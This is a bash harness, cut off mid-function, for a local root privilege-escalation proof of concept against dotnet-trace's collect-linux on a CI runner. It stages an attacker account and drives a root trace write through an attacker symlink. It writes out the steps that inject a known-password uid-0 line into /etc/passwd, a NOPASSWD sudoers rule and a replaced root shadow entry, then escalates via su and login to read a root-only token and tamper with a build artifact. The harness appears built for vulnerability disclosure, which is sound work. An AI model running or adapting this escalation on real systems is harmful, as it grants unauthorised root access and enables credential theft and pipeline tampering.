#!/usr/bin/env bash
# E151 R3 — collect-linux root-write escalation, round 3.
# Runs on the owner-authorized Aeora public runner (ubuntu-latest) only.
# Modes: setup | env | arms | verdict | teardown
#
# R3 attacks the R2 bound: the /etc/shadow write was a DESTRUCTIVE full-file
# replacement.  Three shapes are measured here:
#
#   PASSWD  (headline)  /etc/passwd is world-readable, so the attacker process
#           reads it at start, appends ONE new uid-0 line, and the root trace
#           write re-emits a COMPLETE, valid passwd file through the perf mmap
#           filename (multi-part).  Net effect: +1 line, no original entry lost,
#           /etc/shadow untouched.  The new account is non-shadowed (hash in the
#           passwd field) and pam_unix uses it (passverify.c get_pwd_hash).
#           su r3root -> uid 0; login r3root is the second authenticator.
#   SUDOERS (drop-in)   a NEW /etc/sudoers.d file (nothing pre-existing is
#           destroyed): the binary prelude is a parser error; sudo's own
#           rejection is recorded, and no rule is applied.
#   SHADOW  (R2 shape)  the destructive /etc/shadow replacement, then the root
#           command repairs it from /etc/shadow- (the shadow-utils backup):
#           the repaired file differs from the baseline in exactly one line
#           (root's), every other entry restored.
#
# Everything is inert: synthetic root-only token/artifact fixtures, no
# repository secret is read, no network use by the exploit.
set -uo pipefail

WS="${GITHUB_WORKSPACE:-$(pwd)}"
R3="$WS/e151/r3"
DOTNET=/usr/local/bin/dotnet
export DOTNET_ROOT=/usr/share/dotnet
export DOTNET_CLI_TELEMETRY_OPTOUT=1
export DOTNET_NOLOGO=1
ATT=/home/attacker
LOGD=/tmp/r3
R3D=/root/r3
SU_SALT='e151r3'
SU_PW=""
CALIB_PW='e151r3calib'
PID=""

SU_CMD='id -u > /tmp/r3/su-id; cat /root/r3/ci_token > /tmp/r3/readback; echo R3_PIPELINE_TAMPER >> /tmp/r3/stage/build.txt; chmod 644 /tmp/r3/readback /tmp/r3/stage/build.txt; cp /etc/passwd /root/r3/passwd-written; sha256sum /etc/passwd > /tmp/r3/passwd-written.sha; id -u > /root/r3/root_marker; echo R3_ROOT_OK'

mkdir -p "$LOGD" 2>/dev/null || true
chmod 777 "$LOGD" 2>/dev/null || true

say() { echo "R3|$(date -u +%Y-%m-%dT%H:%M:%SZ)|$*"; }
flag() { printf '%s' "$2" > "$LOGD/$1"; }
rflag() { cat "$LOGD/$1" 2>/dev/null || echo "missing"; }
tool_dll() { sudo find /opt/dhc -name dotnet-trace.dll 2>/dev/null | head -1; }
wait_file() { local f=$1 t=${2:-60} i; for i in $(seq 1 $((t * 2))); do [ -f "$f" ] && return 0; sleep 0.5; done; return 1; }
kill_attacker() {
  sudo pkill -u attacker -f 'Comm.dll' 2>/dev/null
  sudo pkill -u attacker -f 'attacker-arm.sh' 2>/dev/null
  sleep 0.3
}
kill_drivers() { sudo pkill -u attacker -f 'su_driver.py' 2>/dev/null; }
kill_watchdogs() {
  sudo pkill -f 'pw-restore-now' 2>/dev/null
  sudo pkill -f 'sudoers-restore-now' 2>/dev/null
  sudo pkill -f 'sh-restore-now' 2>/dev/null
}

# ---------------------------------------------------------------------------
setup() {
  say "setup:start"
  if [ ! -x /usr/share/dotnet/dotnet ] || ! /usr/share/dotnet/dotnet --list-sdks 2>/dev/null | grep -qE '^11\.0\.'; then
    curl -sSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh
    sudo bash /tmp/dotnet-install.sh --channel 11.0 --version 11.0.101 --install-dir /usr/share/dotnet --no-path 2>&1 | tail -3
  fi
  sudo ln -sf /usr/share/dotnet/dotnet /usr/local/bin/dotnet
  sudo rm -rf /opt/dhc && sudo mkdir -p /opt/dhc
  sudo env DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 "$DOTNET" tool install --tool-path /opt/dhc dotnet-trace --version 10.0.750501 2>&1 | tail -3
  say "tool_dll=$(tool_dll)"

  id attacker >/dev/null 2>&1 || sudo useradd -u 2001 -m -s /bin/bash attacker
  sudo userdel -r r3calib >/dev/null 2>&1 || true
  sudo useradd -u 3001 -m -s /bin/bash r3calib
  echo "r3calib:$CALIB_PW" | sudo chpasswd
  sudo rm -rf "$ATT/bin" "$ATT/attacker-arm.sh" "$ATT/evil1.rhai" "$ATT/su_driver.py"
  sudo mkdir -p "$ATT/bin"
  rm -rf /tmp/comm-build /tmp/comm-obj
  DOTNET_CLI_HOME=/tmp/dotnet-home "$DOTNET" build -c Release "$R3/comm/Comm.csproj" -o /tmp/comm-build 2>&1 | tail -5
  sudo cp -r /tmp/comm-build/. "$ATT/bin/"
  sudo cp "$R3/attacker-arm.sh" "$ATT/attacker-arm.sh"
  sudo cp "$R3/evil1.rhai" "$ATT/evil1.rhai"
  sudo cp "$R3/su_driver.py" "$ATT/su_driver.py"
  sudo chmod 755 "$ATT/attacker-arm.sh" "$ATT/su_driver.py"
  sudo chown -R attacker:attacker "$ATT"

  # synthetic root-only fixtures (NOT real CI credentials; generated in-run)
  sudo rm -rf "$R3D" /tmp/r3/stage
  sudo install -d -m 0700 "$R3D"
  sudo install -d -m 0755 /tmp/r3/stage
  token=$(head -c 16 /dev/urandom | od -An -tx1 | tr -d ' \n')
  printf '%s\n' "$token" | sudo tee "$R3D/ci_token" >/dev/null
  sudo chmod 600 "$R3D/ci_token"
  printf 'R3-BUILD-ARTIFACT-V1\n' | sudo tee /tmp/r3/stage/build.txt >/dev/null
  sudo chmod 644 /tmp/r3/stage/build.txt
  sudo chown root:root /tmp/r3/stage/build.txt
  sudo sha256sum /tmp/r3/stage/build.txt | cut -d' ' -f1 | sudo tee /tmp/r3/stage/before.sha256 >/dev/null
  sudo chmod 644 /tmp/r3/stage/before.sha256

  # attacker password for the injected credentials (generated in-run)
  SU_PW=$(head -c 12 /dev/urandom | od -An -tx1 | tr -d ' \n')
  printf '%s\n' "$SU_PW" > "$LOGD/su_pw"
  chmod 644 "$LOGD/su_pw"
  printf '%s\n' "$SU_PW" | sudo tee "$R3D/su_pw" >/dev/null
  sudo chmod 600 "$R3D/su_pw"
  hash=$(openssl passwd -6 -salt "$SU_SALT" "$SU_PW" 2>/dev/null)
  say "setup:hash_len=$(printf '%s' "$hash" | wc -c)"
  printf 'r3root:%s:0:0:E151 rescue:/root:/bin/bash\n' "$hash" > "$LOGD/line-r3root.txt"
  printf 'root:%s:19900:0:99999:7:::\n' "$hash" > "$LOGD/line-shadow.txt"
  printf 'attacker ALL=(ALL:ALL) NOPASSWD: ALL\n' > "$LOGD/line-sudoers.txt"
  chmod 644 "$LOGD/line-"*.txt

  # make /etc/passwd- and /etc/shadow- complete baselines: a benign add/remove
  # of a throwaway account leaves the *- backups holding every real entry (plus
  # the throwaway, which the repair filters by the live passwd).  This models a
  # normal host where the shadow-utils backups exist.
  sudo useradd -M -s /usr/sbin/nologin r3tmp >/dev/null 2>&1 || true
  sudo userdel r3tmp >/dev/null 2>&1 || true

  # baseline copies, taken AFTER the calibration account exists and the backups
  # are complete, so the attack replaces exactly the state the watchdog restores.
  sudo cp /etc/passwd "$R3D/passwd.bak"
  sudo cp /etc/shadow "$R3D/shadow.bak"
  sudo chmod 600 "$R3D/passwd.bak" "$R3D/shadow.bak"
  sudo sha256sum /etc/passwd | cut -d' ' -f1 > "$LOGD/passwd-before.sha256"
  sudo sha256sum /etc/shadow | cut -d' ' -f1 > "$LOGD/shadow-before.sha256"
  say "setup:passwd_before=$(cat "$LOGD/passwd-before.sha256") shadow_before=$(cat "$LOGD/shadow-before.sha256")"

  # valid-entry extractor and baselines (readable copies for the runner side)
  cat > "$LOGD/valid_passwd.awk" <<'AWK'
BEGIN { OFS=":" }
NF==7 && $1 ~ /^[A-Za-z0-9_.][A-Za-z0-9_.-]*$/ && $3 ~ /^[0-9]+$/ && $4 ~ /^[0-9]+$/ { print }
AWK
  chmod 644 "$LOGD/valid_passwd.awk"
  sudo awk -f "$LOGD/valid_passwd.awk" "$R3D/passwd.bak" | sudo tee "$LOGD/passwd-valid-before.txt" >/dev/null
  sudo chmod 644 "$LOGD/passwd-valid-before.txt"
  getent passwd | cut -d: -f1 | sort > "$LOGD/getent-before.txt" 2>/dev/null || true
  wc -l < "$LOGD/passwd-valid-before.txt" > "$LOGD/passwd-valid-before.count"

  # the root-side repair script for the destructive SHADOW arm
  cat > /tmp/r3/repair-shadow.sh <<'REPAIR'
#!/bin/bash
# E151 R3: post-root repair of the destructively written /etc/shadow.
# Rebuild every original entry from /etc/shadow- (the shadow-utils backup),
# keep only users that still exist in /etc/passwd, then replace root's line with
# the attacker's line.  Net effect: the trace write is undone except root's line.
set -u
awk -F: 'BEGIN{OFS=":"} NR==FNR{names[$1]=1; next} ($1 in names){print}' /etc/passwd /etc/shadow- > /tmp/r3/shadow.repaired
LINE=$(cat /tmp/r3/line-shadow.txt)
awk -v line="$LINE" -F: 'BEGIN{OFS=":"} $1=="root"{if(!done){print line; done=1}; next} {print}' /tmp/r3/shadow.repaired > /tmp/r3/shadow.final
chmod 640 /tmp/r3/shadow.final
chown root:shadow /tmp/r3/shadow.final
cp /tmp/r3/shadow.final /etc/shadow
chmod 640 /etc/shadow
chown root:shadow /etc/shadow
cp /etc/shadow /root/r3/shadow-repaired
id -u > /tmp/r3/shadow-uid
echo R3_SHADOW_REPAIRED
REPAIR
  sudo chown root:root /tmp/r3/repair-shadow.sh
  sudo chmod 755 /tmp/r3/repair-shadow.sh

  # no sshd anywhere: model a headless host (stop service AND socket activation)
  for u in ssh.service ssh.socket sshd.service sshd.socket; do sudo systemctl stop "$u" >/dev/null 2>&1 || true; done
  sudo pkill -x sshd >/dev/null 2>&1 || true
  if [ -x /usr/sbin/sshd ]; then sudo mv /usr/sbin/sshd /usr/sbin/sshd.r3-disabled; fi
  say "sshd_path=$(command -v sshd || echo none) sshd_procs=$(pgrep -a sshd 2>/dev/null | wc -l) port22=$(ss -ltn 2>/dev/null | grep -c ':22 ' || true)"

  sudo rm -f /etc/sudoers.d/e151r3 /etc/ld.so.preload

  # instrument calibration: su + pty + PAM work (separate account, before attack)
  rm -f "$LOGD/calib-go" "$LOGD/calib-done" "$LOGD/su-calib.log"
  sudo -u attacker nohup python3 "$ATT/su_driver.py" --mode su --user r3calib --pass "$CALIB_PW" --cmd 'id -u; echo SU_CALIB_OK' --out "$LOGD/su-calib.log" --trigger "$LOGD/calib-go" --done "$LOGD/calib-done" --timeout 30 --trigger-timeout 60 > "$LOGD/calib-driver.out" 2>&1 &
  sleep 0.5
  touch "$LOGD/calib-go"
  wait_file "$LOGD/calib-done" 60
  sleep 0.3
  if grep -a -q 'SU_CALIB_OK' "$LOGD/su-calib.log" 2>/dev/null; then flag su.instrument calib_ok; say "SU_CALIB_OK=yes"; else flag su.instrument calib_failed; say "SU_CALIB_OK=no"; fi
  grep -a -v "$CALIB_PW" "$LOGD/su-calib.log" 2>/dev/null | tail -8

  say "setup:done"
}

env_probe() {
  say "env:start"
  {
    uname -a
    echo "--- perf/protected sysctls"
    echo "perf_event_paranoid=$(cat /proc/sys/kernel/perf_event_paranoid 2>/dev/null)"
    sudo sysctl -w kernel.perf_event_paranoid=1 >/dev/null 2>&1 || echo "sysctl:denied"
    echo "protected_symlinks=$(cat /proc/sys/fs/protected_symlinks) protected_hardlinks=$(cat /proc/sys/fs/protected_hardlinks) protected_fifos=$(cat /proc/sys/fs/protected_fifos) protected_regular=$(cat /proc/sys/fs/protected_regular)"
    echo "user_events=$(ls -d /sys/kernel/tracing/events/user_events 2>&1)"
    echo "--- dotnet"
    "$DOTNET" --info 2>&1 | sed -n '1,16p'
    echo "--- served bits (dotnet-trace 10.0.750501)"
    find /opt/dhc -name '*.nupkg' -o -name 'dotnet-trace.dll' -o -name 'librecordtrace.so' 2>/dev/null | sort | while read -r f; do
      printf '%s  %s\n' "$(sha256sum "$f" | cut -d' ' -f1)" "$f"
    done
    echo "--- auth stack"
    echo "su=$(command -v su || echo none) version=$(su --version 2>/dev/null | head -1 || echo none)"
    echo "login=$(command -v login || echo none)"
    echo "openssl=$(openssl version 2>/dev/null || echo none)"
    echo "nsswitch_passwd=$(grep -E '^passwd:' /etc/nsswitch.conf 2>/dev/null || echo none)"
    echo "nsswitch_shadow=$(grep -E '^shadow:' /etc/nsswitch.conf 2>/dev/null || echo none)"
    echo "nscd=$(pgrep -a nscd 2>/dev/null | tr '\n' ';' || echo none)"
    echo "--- essential-package facts (su/login/PAM/passwd)"
    dpkg-query -W -f='${Package} essential=${Essential} priority=${Priority} version=${Version}\n' util-linux login libpam-runtime libpam-modules passwd 2>/dev/null || true
    echo "dpkg_su=$(dpkg -S /usr/bin/su 2>&1 | head -1)"
    echo "dpkg_login=$(dpkg -S /usr/bin/login 2>&1 | head -1)"
    echo "--- pam su (uncommented)"
    grep -vE '^\s*#|^\s*$' /etc/pam.d/su 2>/dev/null | head -30
    echo "--- pam login (uncommented, securetty line)"
    grep -vE '^\s*#|^\s*$' /etc/pam.d/login 2>/dev/null | head -30
    echo "securetty=$( [ -e /etc/securetty ] && echo present || echo absent )"
    echo "--- sshd absence and :22 listener identity"
    echo "sshd_path=$(command -v sshd || echo none) sshd_procs=$(pgrep -a sshd 2>/dev/null | wc -l) port22=$(ss -ltn 2>/dev/null | grep -c ':22 ' || true)"
    sudo ss -ltnp 2>/dev/null | grep ':22 ' || echo "no :22 listener"
    systemctl status 'ssh*' --no-pager 2>/dev/null | sed -n '1,6p' || true
    echo "--- passwd/shadow state"
    sudo stat -c '%U:%G %a %s %n' /etc/passwd /etc/shadow /etc/passwd- /etc/shadow- 2>&1
    echo "passwd_before_sha=$(cat "$LOGD/passwd-before.sha256")"
    echo "shadow_before_sha=$(cat "$LOGD/shadow-before.sha256")"
    echo "passwd_valid_entries=$(cat "$LOGD/passwd-valid-before.count")"
    echo "backup_passwd_has_r3tmp=$(sudo grep -a -c '^r3tmp:' /etc/passwd- 2>/dev/null || echo 0)"
    echo "backup_shadow_has_r3tmp=$(sudo grep -a -c '^r3tmp:' /etc/shadow- 2>/dev/null || echo 0)"
    echo "backup_passwd_all_users=$(sudo awk -f "$LOGD/valid_passwd.awk" /etc/passwd- 2>/dev/null | wc -l)"
    echo "--- attacker preconditions (uid 2001)"
    sudo -u attacker head -1 /etc/passwd >/dev/null 2>&1 && echo "attacker_read_passwd=yes" || echo "attacker_read_passwd=no"
    sudo -u attacker head -1 /etc/shadow >/dev/null 2>&1 && echo "attacker_read_shadow=yes" || echo "attacker_read_shadow=no"
    sudo -u attacker sh -c 'echo x >> /etc/passwd' 2>&1 | head -1 | sed 's/^/attacker_write_passwd: /'
    sudo -u attacker sh -c 'echo x >> /etc/shadow' 2>&1 | head -1 | sed 's/^/attacker_write_shadow: /'
    sudo -u attacker cat /root/r3/ci_token 2>&1 | head -1 | sed 's/^/attacker_read_token: /'
    sudo -u attacker sh -c 'echo x >> /tmp/r3/stage/build.txt' 2>&1 | head -1 | sed 's/^/attacker_append_artifact: /'
    echo "--- fixtures"
    sudo stat -c '%U:%G %a %s %n' "$R3D/ci_token" /tmp/r3/stage/build.txt /tmp/r3/stage/before.sha256 2>&1
    echo "artifact_before_sha=$(sudo cat /tmp/r3/stage/before.sha256 2>/dev/null)"
    echo "line_r3root=$(cat "$LOGD/line-r3root.txt")"
    echo "line_shadow=$(cat "$LOGD/line-shadow.txt")"
    echo "--- tool help (collect-linux)"
    sudo bash -c "cd /root && exec $DOTNET $(tool_dll) collect-linux --help" 2>&1 | head -24
  } | tee "$LOGD/env.log"

  # flags measured in env (the attacker is denied the fixtures)
  sudo -u attacker sh -c 'echo x >> /etc/passwd' >/dev/null 2>&1 && flag env.attacker_passwd_write yes || flag env.attacker_passwd_write no
  sudo -u attacker sh -c 'echo x >> /etc/shadow' >/dev/null 2>&1 && flag env.attacker_shadow_write yes || flag env.attacker_shadow_write no
  sudo -u attacker cat "$R3D/ci_token" >/dev/null 2>&1 && flag env.attacker_token_read yes || flag env.attacker_token_read no
  sudo -u attacker sh -c 'echo x >> /tmp/r3/stage/build.txt' >/dev/null 2>&1 && flag env.attacker_artifact_append yes || flag env.attacker_artifact_append no
  sudo -u attacker head -1 /etc/passwd >/dev/null 2>&1 && flag env.attacker_reads_passwd yes || flag env.attacker_reads_passwd no
  sudo -u attacker head -1 /etc/shadow >/dev/null 2>&1 && flag env.attacker_reads_shadow yes || flag env.attacker_reads_shadow no
  say "env:done"
}

# ---------------------------------------------------------------------------
# generic trace arm: only the traced process's comm changes between arms
arm_prepare() {
  local mode=$1 d=$2 spec=$3 appmode=$4 tgt=$5 comm=$6
  say "arm:$mode:prepare dir=$d target=$tgt comm=$comm appmode=$appmode"
  kill_attacker
  kill_drivers
  sudo rm -rf "$d" >/dev/null 2>&1
  sudo -u attacker mkdir -p "$d"
  sudo -u attacker chmod 777 "$d"
  sudo -u attacker nohup "$DOTNET" "$ATT/bin/Comm.dll" "$comm" "$d" "$spec" "$d/go" "$appmode" > "$d/app.log" 2>&1 &
  local i
  for i in $(seq 1 80); do [ -s "$d/pid" ] && break; sleep 0.1; done
  PID=$(cat "$d/pid" 2>/dev/null)
  sleep 1
  sudo -u attacker nohup sh "$ATT/attacker-arm.sh" "$d" 40 "$ATT/evil1.rhai" "$tgt" >/dev/null 2>&1 &
  sleep 0.5
  say "arm:$mode:target pid=${PID:-NONE} comm=[$(sudo cat "/proc/${PID}/comm" 2>/dev/null)] owner=$(sudo stat -c %U "/proc/${PID}" 2>/dev/null)"
  if [ -z "$PID" ]; then say "arm:$mode:NO_PID"; sudo cat "$d/app.log" 2>/dev/null; fi
}

arm_root() {
  local mode=$1 extra=${2:-}
  timeout 120 sudo bash -c "cd /root && exec $DOTNET $(tool_dll) collect-linux -p $PID --duration 00:00:00:04 $extra" > "$LOGD/$mode-root.log" 2>&1
  local rc=$?
  echo "ROOT_RC=$rc" >> "$LOGD/$mode-root.log"
  say "arm:$mode:root-done rc=$rc pid=$PID"
  sleep 2
}

start_driver() {
  local tag=$1 mode=$2 user=$3 pass=$4 cmd=$5 out=$6 trig=$7 donef=$8
  sudo -u attacker nohup python3 "$ATT/su_driver.py" --mode "$mode" --user "$user" --pass "$pass" --cmd "$cmd" \
    --out "$out" --trigger "$trig" --done "$donef" --timeout 60 --trigger-timeout 180 > "$LOGD/driver-$tag.out" 2>&1 &
  say "driver:$tag:started mode=$mode user=$user"
}

arm_gather_common() {
  local mode=$1 d=$2 tgt=$3
  {
    echo "=== mode=$mode dir=$d target=$tgt pid=$PID"
    echo "--- comm: $(sudo cat "/proc/$PID/comm" 2>/dev/null)"
    echo "--- app log"; sudo cat "$d/app.log" 2>/dev/null
    echo "--- root collect-linux output"; cat "$LOGD/$mode-root.log" 2>/dev/null
    echo "--- attacker log"; sudo cat "$d/attacker.log" 2>/dev/null
    echo "--- root-owned entries in attacker dir"; sudo find "$d" -maxdepth 1 -user root -printf '%u %m %s %p\n' 2>/dev/null
    echo "--- target stat"; sudo stat -c '%U:%G %a %s %y %n' "$tgt" 2>&1
    echo "--- target head bytes"; sudo head -c 48 "$tgt" 2>/dev/null | od -An -tx1 | head -3
  } | tee "$LOGD/$mode-gather.log"
}

# ---------------------------------------------------------------------------
arm_control() {
  local mode=$1 d=$2 comm=$3 extra=${4:-}
  say "arm:$mode:start"
  rm -f "$LOGD/$mode-su.log" "$LOGD/$mode-su-go" "$LOGD/$mode-su-done"
  arm_prepare "$mode" "$d" "$LOGD/line-r3root.txt" single "$d/never" "$comm"
  start_driver "$mode-su" su root "$SU_PW" 'id -u; echo R3_CTRL_SU_OK' "$LOGD/$mode-su.log" "$LOGD/$mode-su-go" "$LOGD/$mode-su-done"
  arm_root "$mode" "$extra"
  touch "$LOGD/$mode-su-go"
  wait_file "$LOGD/$mode-su-done" 60
  sleep 0.3
  {
    echo "=== $mode su attempt transcript (uid 2001)"
    cat "$LOGD/$mode-su.log" 2>/dev/null
    echo "=== $mode driver stdout"; cat "$LOGD/driver-$mode-su.out" 2>/dev/null
  } | tee "$LOGD/$mode-driver-gather.log"
  arm_gather_common "$mode" "$d" "$d/never"
  local rootfiles
  rootfiles=$(sudo find "$d" -maxdepth 1 -user root 2>/dev/null | wc -l)
  [ "$rootfiles" -eq 0 ] && flag "$mode.no_root_write" yes || flag "$mode.no_root_write" no
  if grep -a -q 'R3_CTRL_SU_OK' "$LOGD/$mode-su.log" 2>/dev/null; then flag "$mode.su_denied" no; else flag "$mode.su_denied" yes; fi
  [ "$(sha256sum /etc/passwd | cut -d' ' -f1)" = "$(cat "$LOGD/passwd-before.sha256" 2>/dev/null)" ] && flag "$mode.passwd_unchanged" yes || flag "$mode.passwd_unchanged" no
  [ "$(sudo sha256sum /etc/shadow | cut -d' ' -f1)" = "$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)" ] && flag "$mode.shadow_unchanged" yes || flag "$mode.shadow_unchanged" no
  grep -q 'Output File.*: /root/explicit.nettrace' "$LOGD/$mode-root.log" 2>/dev/null && flag "$mode.oflag_path" yes || flag "$mode.oflag_path" no
  say "arm:$mode:done no_root_write=$(rflag "$mode.no_root_write") su_denied=$(rflag "$mode.su_denied") passwd_unchanged=$(rflag "$mode.passwd_unchanged")"
}

# ---------------------------------------------------------------------------
# A1 — PASSWD: non-destructive constructive rewrite, new uid-0 account.
arm_passwd() {
  local mode=passwd d=/tmp/dhcP tgt=/etc/passwd
  say "arm:passwd:start"
  rm -f "$LOGD"/pw-*.log "$LOGD"/pw-*-go "$LOGD"/pw-*-done "$LOGD/pw-restore-now" "$LOGD/pw-restored" \
        "$LOGD/calib-id" "$LOGD/login-id" "$LOGD/suroot-id" "$LOGD/su-id" "$LOGD/readback" "$LOGD/passwd-valid.diff"
  sudo rm -f "$R3D/passwd-written" "$R3D/root_marker" 2>/dev/null
  arm_prepare "$mode" "$d" "$LOGD/line-r3root.txt" passwd "$tgt" /tmp/dhcP/x
  start_driver pw-calib su r3calib "$CALIB_PW" 'id -u > /tmp/r3/calib-id; echo R3_CALIB_POST_OK' "$LOGD/pw-calib.log" "$LOGD/pw-calib-go" "$LOGD/pw-calib-done"
  start_driver pw-login login r3root "$SU_PW" 'id -u > /tmp/r3/login-id; echo R3_LOGIN_OK' "$LOGD/pw-login.log" "$LOGD/pw-login-go" "$LOGD/pw-login-done"
  start_driver pw-suroot su root "$SU_PW" 'id -u > /tmp/r3/suroot-id; echo R3_SUROOT_OK' "$LOGD/pw-suroot.log" "$LOGD/pw-suroot-go" "$LOGD/pw-suroot-done"
  start_driver pw-su su r3root "$SU_PW" "$SU_CMD" "$LOGD/pw-su.log" "$LOGD/pw-su-go" "$LOGD/pw-su-done"
  # root watchdog: restores the baseline passwd even if NSS/sudo break.
  sudo nohup bash -c "for i in \$(seq 1 240); do [ -f $LOGD/pw-restore-now ] && break; sleep 1; done; cp $R3D/passwd.bak /etc/passwd; chmod 644 /etc/passwd; chown root:root /etc/passwd; touch $LOGD/pw-restored; echo PW_WATCHDOG=\$(date -u +%Y-%m-%dT%H:%M:%SZ) >> $R3D/watchdog.txt" > "$LOGD/pw-watchdog.log" 2>&1 &
  say "arm:passwd:watchdog up"
  arm_root "$mode"
  sleep 1

  # ---- non-destructive checks on the written file (readable by the runner) ----
  stat -c 'passwd_written %U:%G %a %s %y' /etc/passwd 2>&1 | tee "$LOGD/passwd-stat.txt"
  head -c 48 /etc/passwd 2>/dev/null | od -An -tx1 | head -3 | tee "$LOGD/passwd-head.txt"
  cp /etc/passwd "$LOGD/passwd-live.bin" 2>/dev/null
  sha256sum "$LOGD/passwd-live.bin" | cut -d' ' -f1 > "$LOGD/passwd-live.sha256" 2>/dev/null
  sudo sha256sum /etc/shadow | cut -d' ' -f1 > "$LOGD/pw-shadow-during.sha256" 2>/dev/null
  awk -f "$LOGD/valid_passwd.awk" /etc/passwd > "$LOGD/passwd-valid-after.txt" 2>/dev/null
  diff -u "$LOGD/passwd-valid-before.txt" "$LOGD/passwd-valid-after.txt" > "$LOGD/passwd-valid.diff" 2>&1
  local added removed
  added=$(grep -c '^+[^+]' "$LOGD/passwd-valid.diff" 2>/dev/null || true)
  removed=$(grep -c '^-[^-]' "$LOGD/passwd-valid.diff" 2>/dev/null || true)
  echo "passwd_valid_before=$(cat "$LOGD/passwd-valid-before.count" 2>/dev/null) passwd_valid_after=$(wc -l < "$LOGD/passwd-valid-after.txt" 2>/dev/null) added=$added removed=$removed"
  cat "$LOGD/passwd-valid.diff"
  getent passwd | cut -d: -f1 | sort > "$LOGD/getent-after.txt" 2>/dev/null || true
  diff -u "$LOGD/getent-before.txt" "$LOGD/getent-after.txt" > "$LOGD/getent.diff" 2>&1 || true
  echo "getent_diff_lines=$(wc -l < "$LOGD/getent.diff")"
  cat "$LOGD/getent.diff"
  echo "getent_r3root=$(getent passwd r3root 2>&1 | head -1)"
  echo "getent_runner=$(getent passwd runner 2>&1 | head -1)"
  echo "getent_root=$(getent passwd root 2>&1 | head -1)"
  echo "root_line_count=$(grep -a -c '^root:x:0:0:root:/root:/bin/bash$' /etc/passwd 2>/dev/null || true)"
  echo "runner_line_count=$(grep -a -c '^runner:' /etc/passwd 2>/dev/null || true)"
  echo "shadow_sha=$(sudo sha256sum /etc/shadow 2>/dev/null | cut -d' ' -f1)"

  # sudo must still work (passwd reconstructed); if not, restore immediately
  if sudo -n true >/dev/null 2>&1; then flag pw.sudo_ok yes; say "arm:passwd:sudo=ok"; else
    flag pw.sudo_ok no; say "arm:passwd:SUDO_BROKEN restoring"; touch "$LOGD/pw-restore-now"; wait_file "$LOGD/pw-restored" 30
  fi

  # ---- the only new credential must be the new line: su root stays locked ----
  touch "$LOGD/pw-suroot-go"; wait_file "$LOGD/pw-suroot-done" 60; sleep 0.2
  grep -a -q 'R3_SUROOT_OK' "$LOGD/pw-suroot.log" 2>/dev/null && flag pw.suroot_locked no || flag pw.suroot_locked yes

  # ---- an existing account still authenticates through PAM after the rewrite ----
  touch "$LOGD/pw-calib-go"; wait_file "$LOGD/pw-calib-done" 60; sleep 0.2
  grep -a -q 'R3_CALIB_POST_OK' "$LOGD/pw-calib.log" 2>/dev/null && flag pw.postwrite_calib yes || flag pw.postwrite_calib no
  echo "calib_id=$(cat "$LOGD/calib-id" 2>/dev/null)"

  # ---- second authenticator: login on a fresh pty as the new uid-0 account ----
  touch "$LOGD/pw-login-go"; wait_file "$LOGD/pw-login-done" 75; sleep 0.2
  if grep -a -q 'R3_LOGIN_OK' "$LOGD/pw-login.log" 2>/dev/null; then flag pw.login_root yes;
  elif grep -a -qi 'refused\|not permitted\|securetty' "$LOGD/pw-login.log" 2>/dev/null; then flag pw.login_root blocked;
  else flag pw.login_root unmeasured; fi
  echo "login_id=$(cat "$LOGD/login-id" 2>/dev/null)"

  # ---- escalate: su r3root -> uid 0, root-only readback + pipeline tamper ----
  touch "$LOGD/pw-su-go"; wait_file "$LOGD/pw-su-done" 75; sleep 0.3

  # ---- restore the baseline passwd (lab action, disclosed) ----
  touch "$LOGD/pw-restore-now"; wait_file "$LOGD/pw-restored" 45; sleep 1
  sudo -n true >/dev/null 2>&1 && flag pw.sudo_restored yes || flag pw.sudo_restored no
  [ "$(sha256sum /etc/passwd | cut -d' ' -f1)" = "$(cat "$LOGD/passwd-before.sha256" 2>/dev/null)" ] && flag pw.restored yes || flag pw.restored no

  {
    echo "=== PASSWD arm: written /etc/passwd (root trace write through the attacker symlink)"
    echo "--- su r3root transcript (uid 2001, password redacted)"
    cat "$LOGD/pw-su.log" 2>/dev/null
    echo "--- login r3root transcript (second authenticator, password redacted)"
    cat "$LOGD/pw-login.log" 2>/dev/null
    echo "--- su root (same password; root's original line is locked) transcript"
    cat "$LOGD/pw-suroot.log" 2>/dev/null
    echo "--- su r3calib after the rewrite (existing account still authenticates)"
    cat "$LOGD/pw-calib.log" 2>/dev/null
    echo "--- driver stdout"
    for f in "$LOGD"/driver-pw-*.out; do echo "[$f]"; cat "$f" 2>/dev/null; done
    echo "--- written passwd copy (taken by the root command)"
    sudo stat -c '%U:%G %a %s %y %n' "$R3D/passwd-written" 2>&1
    sudo sha256sum "$R3D/passwd-written" 2>&1
    echo "--- valid-entry diff (baseline -> written, NSS-visible entries)"
    cat "$LOGD/passwd-valid.diff" 2>/dev/null
    echo "--- new uid-0 line"
    grep -a -n -m1 '^r3root:' "$LOGD/passwd-valid-after.txt" 2>/dev/null | cut -c1-220
    echo "--- getent (NSS) before/after"
    cat "$LOGD/getent.diff" 2>/dev/null
    echo "--- shadow untouched"
    echo "shadow_sha_after=$(sudo sha256sum /etc/shadow 2>/dev/null | cut -d' ' -f1)"
    echo "shadow_sha_baseline=$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)"
    echo "=== root context downstream"
    echo "su_uid_file=$(cat "$LOGD/su-id" 2>/dev/null)"
    echo "token_sha=$(sudo sha256sum "$R3D/ci_token" 2>/dev/null | cut -d' ' -f1)"
    echo "readback_sha=$(sha256sum "$LOGD/readback" 2>/dev/null | cut -d' ' -f1)"
    echo "readback_content=$(cat "$LOGD/readback" 2>/dev/null)"
    echo "readback_stat=$(stat -c '%U:%G %a %s' "$LOGD/readback" 2>/dev/null)"
    echo "pipeline_before=$(sudo cat /tmp/r3/stage/before.sha256 2>/dev/null)"
    echo "pipeline_after=$(sudo sha256sum /tmp/r3/stage/build.txt 2>/dev/null | cut -d' ' -f1)"
    sudo tail -3 /tmp/r3/stage/build.txt 2>/dev/null
    echo "root_marker=$(sudo cat "$R3D/root_marker" 2>/dev/null)"
    echo "--- attacker direct access (after restore, same fixtures)"
    echo "attacker_read_token=$(sudo -u attacker cat "$R3D/ci_token" 2>&1 | head -1)"
    echo "attacker_append_artifact=$(sudo -u attacker sh -c 'echo x >> /tmp/r3/stage/build.txt' 2>&1 | head -1)"
    echo "attacker_write_passwd=$(sudo -u attacker sh -c 'echo x >> /etc/passwd' 2>&1 | head -1)"
    echo "--- restore"
